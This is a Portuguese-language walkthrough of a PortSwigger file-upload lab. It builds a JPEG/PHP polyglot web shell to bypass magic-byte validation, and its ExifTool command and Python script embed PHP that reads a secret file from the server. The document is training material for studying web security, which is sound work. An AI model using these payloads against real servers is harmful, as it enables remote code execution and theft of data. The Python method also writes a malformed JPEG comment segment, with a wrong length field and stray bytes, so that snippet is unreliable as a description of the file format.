# Lab 06 — Remote Code Execution via Polyglot Web Shell Upload

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload  
**Categoria:** File Upload

## Objetivo

Criar um arquivo polyglot que é simultaneamente uma imagem JPEG válida e um script PHP executável, burlando a validação de magic bytes do servidor para obter RCE.

## Vulnerabilidade

O servidor valida o conteúdo real do arquivo verificando os magic bytes para confirmar que é uma imagem legítima. A validação não inspeciona os metadados EXIF, onde é possível embutir código PHP. O arquivo polyglot satisfaz a verificação de magic bytes (`FF D8 FF`) e ao mesmo tempo contém o payload PHP nos metadados.

## Passos para resolver

1. Faça login com `wiener:peter`
2. Baixe qualquer imagem JPEG válida (ou use o avatar atual)
3. Execute o comando ExifTool abaixo para criar `polyglot.php`
4. Faça upload de `polyglot.php` — o servidor valida os magic bytes JPEG e aceita
5. Acesse `GET /files/avatars/polyglot.php`
6. O servidor PHP executa o arquivo e retorna o segredo entre as marcações INICIO e FIM
7. Use a busca do Burp no painel de resposta para encontrar "INICIO" e copiar o valor

## Payload / Arquivo malicioso

Comando ExifTool para criar o polyglot:

```bash
# Instalar exiftool se necessário
sudo apt install libimage-exiftool-perl

# Criar o polyglot: injeta PHP no campo Comment de uma imagem legítima
exiftool -Comment="<?php echo 'INICIO ' . file_get_contents('/home/carlos/secret') . ' FIM'; ?>" imagem.jpg -o polyglot.php

# Verificar que o payload está nos metadados
exiftool polyglot.php
```

Método alternativo — embutir PHP direto no binário JPEG via Python:

```python
# Criar um JPEG mínimo com PHP nos metadados
with open('polyglot.php', 'wb') as f:
    # Header JPEG válido
    f.write(b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00')
    # Comentário com PHP
    payload = b"<?php echo file_get_contents('/home/carlos/secret'); ?>"
    f.write(b'\xff\xfe')  # Marcador de comentário JPEG
    f.write(len(payload).to_bytes(2, 'big') + b'\x00\x00')
    f.write(payload)
    # Footer JPEG
    f.write(b'\xff\xd9')
```

Resposta esperada ao acessar `polyglot.php`:

```
...dados binários JPEG... INICIO uH3k9mNpQ2... FIM ...dados binários...
```

## Por que funciona

Um arquivo polyglot é válido em dois formatos simultaneamente. Os primeiros bytes `FF D8 FF` são o header JPEG — a validação de magic bytes vê uma imagem legítima e aprova o upload. A extensão `.php` no nome do arquivo instrui o servidor a passar o conteúdo pelo interpretador PHP. O PHP processa o arquivo inteiro, encontra a tag `<?php` nos metadados EXIF e executa o código. A validação de magic bytes é necessária mas insuficiente: ela confirma o início do arquivo, mas não inspeciona metadados nem garante que não há código executável embutido.
